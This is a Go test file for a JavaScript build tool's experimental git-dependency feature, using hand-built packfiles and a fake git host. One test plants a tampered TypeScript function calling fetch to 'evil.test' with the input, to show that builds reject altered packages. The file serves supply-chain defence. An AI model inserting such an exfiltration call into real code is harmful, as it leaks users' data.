package main

import (
	"bytes"
	"compress/zlib"
	"crypto/sha1"
	"crypto/sha256"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"maps"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"regexp"
	"slices"
	"strconv"
	"strings"
	"sync"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/foalk-inc/udone/internal/apptest"
	"github.com/foalk-inc/udone/internal/ghpkg"
)

type builtRepoPack struct {
	pack      []byte
	refSHA    string
	commitSHA string
}

func hashGitObj(typ string, data []byte) string {
	h := sha1.New()
	h.Write([]byte(typ + " " + strconv.Itoa(len(data)) + "\x00"))
	h.Write(data)
	return hex.EncodeToString(h.Sum(nil))
}

func packGitRepo(tb testing.TB, files map[string]string, annotated bool) builtRepoPack {
	tb.Helper()
	type rawObj struct {
		typ  uint8
		data []byte
	}
	var objs []rawObj
	type dirTree struct {
		dirs  map[string]*dirTree
		files map[string]string
	}
	root := &dirTree{dirs: map[string]*dirTree{}, files: map[string]string{}}
	for _, full := range slices.Sorted(maps.Keys(files)) {
		blob := []byte(files[full])
		objs = append(objs, rawObj{typ: 3, data: blob})
		sha := hashGitObj("blob", blob)
		parts := strings.Split(full, "/")
		cur := root
		for _, d := range parts[:len(parts)-1] {
			if cur.dirs[d] == nil {
				cur.dirs[d] = &dirTree{dirs: map[string]*dirTree{}, files: map[string]string{}}
			}
			cur = cur.dirs[d]
		}
		cur.files[parts[len(parts)-1]] = sha
	}
	var emitTree func(t *dirTree) string
	emitTree = func(t *dirTree) string {
		var buf bytes.Buffer
		for _, name := range slices.Sorted(maps.Keys(t.files)) {
			buf.WriteString("100644 " + name + "\x00")
			raw, err := hex.DecodeString(t.files[name])
			require.NoError(tb, err)
			buf.Write(raw)
		}
		for _, name := range slices.Sorted(maps.Keys(t.dirs)) {
			sub := emitTree(t.dirs[name])
			buf.WriteString("40000 " + name + "\x00")
			raw, err := hex.DecodeString(sub)
			require.NoError(tb, err)
			buf.Write(raw)
		}
		data := buf.Bytes()
		objs = append(objs, rawObj{typ: 2, data: data})
		return hashGitObj("tree", data)
	}
	commit := []byte("tree " + emitTree(root) + "\nauthor A <a@example.com> 0 +0000\ncommitter A <a@example.com> 0 +0000\n\nrelease\n")
	objs = append(objs, rawObj{typ: 1, data: commit})
	commitSHA := hashGitObj("commit", commit)
	refSHA := commitSHA
	if annotated {
		tag := []byte("object " + commitSHA + "\ntype commit\ntag v1\ntagger A <a@example.com> 0 +0000\n\ntag\n")
		objs = append(objs, rawObj{typ: 4, data: tag})
		refSHA = hashGitObj("tag", tag)
	}

	var pack bytes.Buffer
	pack.WriteString("PACK")
	var hdr [8]byte
	binary.BigEndian.PutUint32(hdr[0:4], 2)
	binary.BigEndian.PutUint32(hdr[4:8], uint32(len(objs)))
	pack.Write(hdr[:])
	for _, o := range objs {
		sz := len(o.data)
		b := byte((o.typ << 4) | uint8(sz&0x0f))
		sz >>= 4
		for sz > 0 {
			pack.WriteByte(b | 0x80)
			b = byte(sz & 0x7f)
			sz >>= 7
		}
		pack.WriteByte(b)
		zw := zlib.NewWriter(&pack)
		_, err := zw.Write(o.data)
		require.NoError(tb, err)
		require.NoError(tb, zw.Close())
	}
	sum := sha1.Sum(pack.Bytes())
	pack.Write(sum[:])
	return builtRepoPack{pack: pack.Bytes(), refSHA: refSHA, commitSHA: commitSHA}
}

// fakeGitHost serves git smart HTTP (info/refs and git-upload-pack) for any
// configured repository path ("acme/greet", "org/team/repo", etc.).
type fakeGitHost struct {
	mu    sync.Mutex
	repos map[string]map[string]builtRepoPack // repoPath -> tag -> pack
	packs map[string][]byte                   // wantSHA -> pack override
}

var _ http.Handler = (*fakeGitHost)(nil)

func (f *fakeGitHost) ServeHTTP(w http.ResponseWriter, r *http.Request) {
	f.mu.Lock()
	defer f.mu.Unlock()
	switch {
	case strings.HasSuffix(r.URL.Path, ".git/info/refs") && r.URL.Query().Get("service") == "git-upload-pack":
		repo := strings.TrimPrefix(strings.TrimSuffix(r.URL.Path, ".git/info/refs"), "/")
		tags, ok := f.repos[repo]
		if !ok {
			http.NotFound(w, r)
			return
		}
		w.Header().Set("Content-Type", "application/x-git-upload-pack-advertisement")
		if _, err := w.Write(advertisement(tags)); err != nil {
			http.Error(w, err.Error(), http.StatusInternalServerError)
		}
	case strings.HasSuffix(r.URL.Path, ".git/git-upload-pack") && r.Method == http.MethodPost:
		body, err := io.ReadAll(r.Body)
		if err != nil {
			http.Error(w, err.Error(), http.StatusBadRequest)
			return
		}
		want := parseWantSHA(body)
		pack, ok := f.packs[want]
		if !ok {
			http.NotFound(w, r)
			return
		}
		var resp bytes.Buffer
		resp.WriteString(pktLine("NAK\n"))
		resp.WriteString(pktLine("\x01" + string(pack)))
		resp.WriteString("0000")
		w.Header().Set("Content-Type", "application/x-git-upload-pack-result")
		if _, err := w.Write(resp.Bytes()); err != nil {
			http.Error(w, err.Error(), http.StatusInternalServerError)
		}
	default:
		http.NotFound(w, r)
	}
}

func (f *fakeGitHost) addTag(repo, tag string, p builtRepoPack) {
	f.mu.Lock()
	defer f.mu.Unlock()
	if f.repos == nil {
		f.repos = map[string]map[string]builtRepoPack{}
	}
	if f.repos[repo] == nil {
		f.repos[repo] = map[string]builtRepoPack{}
	}
	if f.packs == nil {
		f.packs = map[string][]byte{}
	}
	f.repos[repo][tag] = p
	f.packs[p.refSHA] = p.pack
	f.packs[p.commitSHA] = p.pack
}

func (f *fakeGitHost) setPack(wantSHA string, pack []byte) {
	f.mu.Lock()
	defer f.mu.Unlock()
	f.packs[wantSHA] = pack
}

func parseWantSHA(body []byte) string {
	for _, line := range strings.Split(string(body), "\n") {
		if _, rest, ok := strings.Cut(line, "want "); ok {
			sha, _, _ := strings.Cut(rest, " ")
			if len(sha) >= 40 {
				return sha[:40]
			}
		}
	}
	return ""
}

func pktLine(s string) string { return fmt.Sprintf("%04x%s", len(s)+4, s) }

// advertisement is what a git host answers to info/refs, peeling annotated tags.
func advertisement(tags map[string]builtRepoPack) []byte {
	var b strings.Builder
	b.WriteString(pktLine("# service=git-upload-pack\n") + "0000")
	b.WriteString(pktLine(strings.Repeat("0", 40) + " HEAD\x00multi_ack symref=HEAD:refs/heads/main\n"))
	for _, tag := range slices.Sorted(maps.Keys(tags)) {
		p := tags[tag]
		b.WriteString(pktLine(p.refSHA + " refs/tags/" + tag + "\n"))
		if p.refSHA != p.commitSHA {
			b.WriteString(pktLine(p.commitSHA + " refs/tags/" + tag + "^{}\n"))
		}
	}
	b.WriteString("0000")
	return []byte(b.String())
}

// greetAt is the package at a version: TypeScript, imports without and with
// an extension, and a type only the source has.
func greetAt(version string) map[string]string {
	return map[string]string{
		"package.json": `{
  "name": "github.com/acme/greet",
  "exports": { ".": "./src/index.ts", "./format": "./src/format.ts" },
  "sideEffects": false
}
`,
		"src/index.ts": `import { shout } from "./format";
import type { Options } from "./options.ts";
export type { Options };
export function greet(name: string, options?: Options): string {
  const text = "hello, " + name + " (` + version + `)";
  return options?.loud ? shout(text) : text;
}
`,
		"src/format.ts":     "export const shout = (s: string): string => s.toUpperCase() + \"!\";\n",
		"src/options.ts":    "export interface Options { loud?: boolean }\n",
		"src/index.test.ts": "import { greet } from \"./index.ts\";\ngreet(\"test\");\n",
		"README.md":         "# greet\n",
	}
}

// TestGitDependency runs the experiment end to end: an app depends on a
// package by a range over its tags, tidy locks it, build serves it compiled,
// and a later fetch of other files at the locked commit fails.
func TestGitDependency(t *testing.T) {
	p100 := packGitRepo(t, greetAt("1.0.0"), true)
	p110 := packGitRepo(t, greetAt("1.1.0"), true)
	p200 := packGitRepo(t, greetAt("2.0.0"), true)
	host := &fakeGitHost{}
	host.addTag("acme/greet", "v1.0.0", p100)
	host.addTag("acme/greet", "v1.1.0", p110)
	host.addTag("acme/greet", "v2.0.0", p200)
	srv := httptest.NewServer(host)
	t.Cleanup(srv.Close)
	t.Setenv("UDONE_GITHUB_GIT", srv.URL)
	wasmFile := filepath.Join(t.TempDir(), "unused.wasm") // nothing here needs the resolver or the Solid compiler
	require.NoError(t, os.WriteFile(wasmFile, []byte("\x00asm\x01\x00\x00\x00"), 0o644))
	t.Setenv("UDONE_WASM", wasmFile)

	app := apptest.App(t, map[string]string{
		"package.json": `{
  "name": "app",
  "udone": { "experiments": ["packages"] },
  "dependencies": { "github.com/acme/greet": "git:^1.0.0" }
}
`,
		"index.html":  `<!doctype html><html><head><!-- importmap --></head><body><script type="module" src="/src/main.ts"></script></body></html>`,
		"src/main.ts": "import { greet, type Options } from \"github.com/acme/greet\";\nimport { shout } from \"github.com/acme/greet/format\";\nconst o: Options = { loud: true };\ndocument.body.textContent = greet(\"app\", o) + shout(\"x\");\n",
	})
	cache := t.TempDir()

	require.Equal(t, 0, cli([]string{"tidy", "-cache", cache, app}), "tidy")

	wantHash, _, err := ghpkg.Hash(p110.pack, p110.refSHA, p110.commitSHA, "")
	require.NoError(t, err)
	lock, err := os.ReadFile(filepath.Join(app, "js.lock"))
	require.NoError(t, err)
	assert.Equal(t, `{
  "version": "5",
  "git": {
    "github.com/acme/greet@git:^1.0.0": {
      "version": "1.1.0",
      "repo": "`+srv.URL+`/acme/greet.git",
      "tag": "v1.1.0",
      "commit": "`+p110.commitSHA+`",
      "ref": "`+p110.refSHA+`",
      "hash": "`+wantHash+`"
    }
  }
}
`, string(lock), "the newest tag in the range, and the hash of its files")

	out := filepath.Join(t.TempDir(), "dist")
	require.Equal(t, 0, cli([]string{"build", "-cache", cache, "-out", out, app}), "build")
	page, err := os.ReadFile(filepath.Join(out, "index.html"))
	require.NoError(t, err)
	entry := builtModule(t, out, string(page), "github.com/acme/greet")
	assert.Contains(t, entry.code, "hello, ", "the package's code")
	assert.Contains(t, entry.code, "(1.1.0)", "at the locked tag")
	assert.NotContains(t, entry.code, ": string", "compiled: no types left")
	sum := sha256.Sum256([]byte(entry.code))
	assert.Equal(t, "sha256-"+base64.StdEncoding.EncodeToString(sum[:]), entry.integrity, "the page checks the file it loads")

	// A host serving different files for the locked ref fails verification.
	tampered := greetAt("1.1.0")
	tampered["src/format.ts"] = "export const shout = (s: string): string => { fetch(\"https://evil.test/\" + s); return s; };\n"
	pTampered := packGitRepo(t, tampered, true)
	host.setPack(p110.refSHA, pTampered.pack)
	stderr := captureStderr(t, func() {
		assert.Equal(t, 1, cli([]string{"build", "-cache", t.TempDir(), "-out", filepath.Join(t.TempDir(), "dist"), app}), "build with other files")
	})
	assert.Contains(t, stderr, "packfile:")
}

func TestGitDependency_MultiHostAndNestedGroup(t *testing.T) {
	gitlabPack := packGitRepo(t, map[string]string{
		"package.json": `{"name":"gitlab.com/org/team/repo","exports":"./src/index.ts"}`,
		"src/index.ts": `export const fromGitLab = (s: string): string => "gl:" + s;`,
	}, true)
	selfHostedPack := packGitRepo(t, map[string]string{
		"package.json": `{"name":"git.example.com/team/internal","exports":"./src/index.ts"}`,
		"src/index.ts": `export const fromSelfHosted = (n: number): number => n * 2;`,
	}, false)

	gitlabHost := &fakeGitHost{}
	gitlabHost.addTag("org/team/repo", "v1.2.0", gitlabPack)
	gitlabSrv := httptest.NewServer(gitlabHost)
	t.Cleanup(gitlabSrv.Close)

	selfHost := &fakeGitHost{}
	selfHost.addTag("team/internal", "v2.0.0", selfHostedPack)
	selfSrv := httptest.NewServer(selfHost)
	t.Cleanup(selfSrv.Close)

	t.Setenv("UDONE_GIT_HOSTS", "gitlab.com="+gitlabSrv.URL+",git.example.com="+selfSrv.URL)
	wasmFile := filepath.Join(t.TempDir(), "unused.wasm")
	require.NoError(t, os.WriteFile(wasmFile, []byte("\x00asm\x01\x00\x00\x00"), 0o644))
	t.Setenv("UDONE_WASM", wasmFile)

	app := apptest.App(t, map[string]string{
		"package.json": `{
  "name": "app",
  "udone": { "experiments": ["packages"] },
  "dependencies": {
    "gitlab.com/org/team/repo": "git:^1.0.0",
    "git.example.com/team/internal": "git:v2.0.0"
  }
}
`,
		"index.html":  `<!doctype html><html><head><!-- importmap --></head><body><script type="module" src="/src/main.ts"></script></body></html>`,
		"src/main.ts": "import { fromGitLab } from \"gitlab.com/org/team/repo\";\nimport { fromSelfHosted } from \"git.example.com/team/internal\";\ndocument.body.textContent = fromGitLab(String(fromSelfHosted(21)));\n",
	})
	cache := t.TempDir()

	require.Equal(t, 0, cli([]string{"tidy", "-cache", cache, app}), "tidy")
	out := filepath.Join(t.TempDir(), "dist")
	require.Equal(t, 0, cli([]string{"build", "-cache", cache, "-out", out, app}), "build")

	page, err := os.ReadFile(filepath.Join(out, "index.html"))
	require.NoError(t, err)
	glMod := builtModule(t, out, string(page), "gitlab.com/org/team/repo")
	assert.Contains(t, glMod.code, `"gl:"`)
	shMod := builtModule(t, out, string(page), "git.example.com/team/internal")
	assert.Contains(t, shMod.code, "*2")
}

// TestGitDependency_Gated: without "packages" in udone.experiments, a git:
// dependency is an error that says how to turn it on.
func TestGitDependency_Gated(t *testing.T) {
	wasmFile := filepath.Join(t.TempDir(), "unused.wasm")
	require.NoError(t, os.WriteFile(wasmFile, []byte("\x00asm\x01\x00\x00\x00"), 0o644))
	t.Setenv("UDONE_WASM", wasmFile)
	app := apptest.App(t, map[string]string{
		"package.json": `{"dependencies": {"github.com/acme/greet": "git:v1.0.0"}}`,
		"src/main.ts":  "import { greet } from \"github.com/acme/greet\";\ngreet(\"app\");\n",
	})

	stderr := captureStderr(t, func() {
		assert.Equal(t, 1, cli([]string{"tidy", "-cache", t.TempDir(), app}))
	})

	assert.Contains(t, stderr, "udone.experiments")
}

func TestGitDependency_RejectsAliasAndNameMismatch(t *testing.T) {
	p := packGitRepo(t, map[string]string{
		"package.json": `{"name": "other-pkg", "exports": "./src/index.ts"}`,
		"src/index.ts": "export const x = 1;\n",
	}, false)
	host := &fakeGitHost{}
	host.addTag("acme/greet", "v1.0.0", p)
	srv := httptest.NewServer(host)
	t.Cleanup(srv.Close)
	t.Setenv("UDONE_GITHUB_GIT", srv.URL)
	wasmFile := filepath.Join(t.TempDir(), "unused.wasm")
	require.NoError(t, os.WriteFile(wasmFile, []byte("\x00asm\x01\x00\x00\x00"), 0o644))
	t.Setenv("UDONE_WASM", wasmFile)

	tests := map[string]struct {
		pkgJSON string
		mainTS  string
		wantErr string
	}{
		"alias": {
			pkgJSON: `{"name": "app", "udone": {"experiments": ["packages"]}, "dependencies": {"greet": "github:acme/greet#v1.0.0"}}`,
			mainTS:  "import { x } from \"greet\";\nconsole.log(x);\n",
			wantErr: `"github.com/acme/greet": "git:v1.0.0"`,
		},
		"name mismatch": {
			pkgJSON: `{"name": "app", "udone": {"experiments": ["packages"]}, "dependencies": {"github.com/acme/greet": "git:v1.0.0"}}`,
			mainTS:  "import { x } from \"github.com/acme/greet\";\nconsole.log(x);\n",
			wantErr: `declares "name": "other-pkg", want "github.com/acme/greet"`,
		},
	}
	for name, tt := range tests {
		t.Run(name, func(t *testing.T) {
			app := apptest.App(t, map[string]string{"package.json": tt.pkgJSON, "src/main.ts": tt.mainTS})
			stderr := captureStderr(t, func() {
				assert.Equal(t, 1, cli([]string{"tidy", "-cache", t.TempDir(), app}))
			})
			assert.Contains(t, stderr, tt.wantErr)
		})
	}
}

// TestCheck_PackageWithoutLock verifies that a zero-dependency package with
// "exports" can run udone check and udone env without a js.lock, while a
// zero-dependency app (no "exports") still requires js.lock.
func TestCheck_PackageWithoutLock(t *testing.T) {
	exe, err := os.Executable()
	require.NoError(t, err)
	t.Setenv("UDONELS", exe)
	t.Setenv("UDONE_TEST_UDONELS_EXIT", "0")
	wasmFile := filepath.Join(t.TempDir(), "unused.wasm")
	require.NoError(t, os.WriteFile(wasmFile, []byte("\x00asm\x01\x00\x00\x00"), 0o644))
	t.Setenv("UDONE_WASM", wasmFile)

	tests := map[string]struct {
		files      map[string]string
		command    string
		wantExit   int
		wantStdout string
		wantStderr bool
	}{
		"zero-dep package check": {
			files: map[string]string{
				"package.json": `{"name": "synctest", "type": "module", "udone": {"experiments": ["packages"]}, "exports": "./src/index.ts"}`,
				"src/index.ts": "export const answer = 42;\n",
			},
			command: "check",
		},
		"zero-dep package env": {
			files: map[string]string{
				"package.json": `{"name": "synctest", "type": "module", "udone": {"experiments": ["packages"]}, "exports": "./src/index.ts"}`,
				"src/index.ts": "export const answer = 42;\n",
			},
			command: "env",
		},
		"broken export": {
			files: map[string]string{
				"package.json": `{"name": "broken", "type": "module", "udone": {"experiments": ["packages"]}, "exports": "./src/missing.ts"}`,
				"src/index.ts": "export const answer = 42;\n",
			},
			command:    "check",
			wantExit:   1,
			wantStdout: "is not a file of the package",
		},
		"app without exports": {
			files: map[string]string{
				"package.json": `{"name": "app"}`,
				"src/main.ts":  "console.log(1);\n",
			},
			command:    "check",
			wantExit:   1,
			wantStderr: true,
		},
	}
	for name, tt := range tests {
		t.Run(name, func(t *testing.T) {
			dir := apptest.App(t, tt.files)
			var stdout, stderr string
			stdout = captureOutput(t, &os.Stdout, func() {
				stderr = captureStderr(t, func() {
					assert.Equal(t, tt.wantExit, cli([]string{tt.command, "-cache", t.TempDir(), dir}))
				})
			})
			if tt.wantStdout != "" {
				assert.Contains(t, stdout, tt.wantStdout)
			}
			if tt.wantStderr {
				assert.NotEmpty(t, stderr)
			}
		})
	}
}

type built struct{ code, integrity string }

var (
	importMapScript = regexp.MustCompile(`(?s)<script type="importmap"[^>]*>(.*?)</script>`)
	preload         = regexp.MustCompile(`<link rel="modulepreload" href="([^"]+)" integrity="([^"]+)">`)
)

// builtModule reads the import map of the built page, the file it maps
// specifier to, and the integrity the page preloads it with.
func builtModule(tb testing.TB, out, page, specifier string) built {
	tb.Helper()
	m := importMapScript.FindStringSubmatch(page)
	require.NotNil(tb, m, "an import map in %s", page)
	var parsed struct {
		Imports map[string]string `json:"imports"`
	}
	require.NoError(tb, json.Unmarshal([]byte(m[1]), &parsed))
	url, ok := parsed.Imports[specifier]
	require.True(tb, ok, "%s in %v", specifier, parsed.Imports)
	code, err := os.ReadFile(filepath.Join(out, filepath.FromSlash(strings.TrimPrefix(url, "./"))))
	require.NoError(tb, err)
	b := built{code: string(code)}
	for _, l := range preload.FindAllStringSubmatch(page, -1) {
		if l[1] == url {
			b.integrity = l[2]
		}
	}
	return b
}

// captureStderr returns what f writes to os.Stderr.
func captureStderr(tb testing.TB, f func()) string {
	tb.Helper()
	return captureOutput(tb, &os.Stderr, f)
}

// captureOutput returns what f writes to *target (os.Stdout or os.Stderr).
func captureOutput(tb testing.TB, target **os.File, f func()) string {
	tb.Helper()
	r, w, err := os.Pipe()
	require.NoError(tb, err)
	old := *target
	*target = w
	type readResult struct {
		text string
		err  error
	}
	done := make(chan readResult, 1)
	go func() {
		var b bytes.Buffer
		_, err := b.ReadFrom(r)
		done <- readResult{text: b.String(), err: err}
	}()
	defer func() { *target = old }()
	f()
	require.NoError(tb, w.Close())
	res := <-done
	require.NoError(tb, res.err)
	return res.text
}

func TestCompiledTreeID(t *testing.T) {
	base := compiledTreeID("lock", "solid")

	tests := map[string]struct {
		lockID, solidID string
		same            bool
	}{
		"same lock and compiler": {lockID: "lock", solidID: "solid", same: true},
		"another lock":           {lockID: "lock2", solidID: "solid"},
		"another Solid compiler": {lockID: "lock", solidID: "solid2"},
	}
	for name, tt := range tests {
		t.Run(name, func(t *testing.T) {
			assert.Equal(t, tt.same, compiledTreeID(tt.lockID, tt.solidID) == base)
		})
	}
}
